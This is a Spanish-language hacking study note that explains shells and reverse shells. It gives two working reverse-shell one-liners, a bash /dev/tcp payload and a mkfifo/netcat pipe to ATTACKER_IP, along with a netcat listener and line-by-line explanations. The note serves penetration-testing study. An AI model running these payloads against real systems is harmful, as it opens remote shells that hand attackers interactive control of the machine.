
------
- tags : #shell #reverseshells #bindshells #forwardshells #netcat #explotación #payloads 
------
##### QUÉ ES UNA SHELL?

Es una interfaz que permite ejecutar comandos en un sistema... por ejemplo /bin/sh ó /bin/bash. En Hacking cuando hablamos de shells remotas nos referimos a diferentes metodos para obtener acceso interactivo de manera remota a una consola (/bin/bash/) en la maquina objetivo

##### QUÉ ES UNA REVERSE SHELL??

Una reverse shell es la conexión inversa de una victima hacia el atacante... Es decir, la maquina comprometida inicia la conexión con el hacker. El servidor/equipo del atacante se pone en escucha a través de [[NETCAT]] y de esa manera establecemos una conexión por tanto una shell. 

---
##### Payload
---

###### Reverse shell clásico

```bash
bash -i >& /dev/tcp/IP_ADD/PORT 0>&1
```


**1. bash -i**

bash es el intérprete de comandos de Linux.

-i indica modo interactivo, es decir, que queremos una shell que acepte comandos de manera interactiva (como si estuvieras dentro de un terminal normal).

**2. >& /dev/tcp/IP_ADD/PORT**

/dev/tcp/IP_ADD/PORT es una pseudo-interfaz especial de Bash que permite abrir conexiones TCP directamente desde la shell.

IP_ADD y PORT debes reemplazarlos con:

IP_ADD: la IP del atacante que escuchará la conexión.

PORT: el puerto que esté escuchando para recibir la shell.

\>& es redirección de salida estándar y de errores hacia esa conexión TCP.

En otras palabras, cualquier cosa que normalmente verías en tu terminal se envía a la máquina atacante.

**3.  0>&1**

Esto redirige la entrada estándar (stdin) desde la salida estándar (stdout) que ya está apuntando a la conexión TCP.

Simplificado: permite que el atacante mande comandos y la shell los ejecute como si fuera un terminal local.

###### Metodo MKFIFO

```bash
mkfifo /tmp/f; cat /tmp/f | /bin/bash -i 2>&1 | nc ATTACKER_IP PORT > /tmp/f
```

Se crea un **named pipe** que básicamente actua como canal de comunicación entre procesos, lo que escribes de un lado se leé del otro, esto permite redirigir la entrada y salida de manera más flexible que /dev/tcp

**Importante** : La victima necesita tener netcat.

```bash
[Atacante]                            [Victima]
  nc -lvp PORT                        mkfifo /tmp/f
    ↑                                cat /tmp/f | /bin/bash -i 2>&1 | nc ATTACKER_IP PORT > /tmp/f
    │
    │ <------ Conexión TCP -----------│
    │                                 │
    │  Recibe stdout/stderr de Bash   │
    │                                 │
    │  Envía comandos al Bash         │
    │                                 │
    └-------------------------------->│
```

1. Atacante: escucha en un puerto con nc -lvp PORT.

2. Victima: crea la tubería /tmp/f con mkfifo.

3. Bash en la víctima lee la tubería (cat /tmp/f | /bin/bash -i) y ejecuta los comandos recibidos.

4. Netcat en la víctima envía todo lo que Bash produce (stdout + stderr) al atacante.

5. Netcat también recibe los comandos del atacante y los escribe en /tmp/f, que Bash está leyendo.
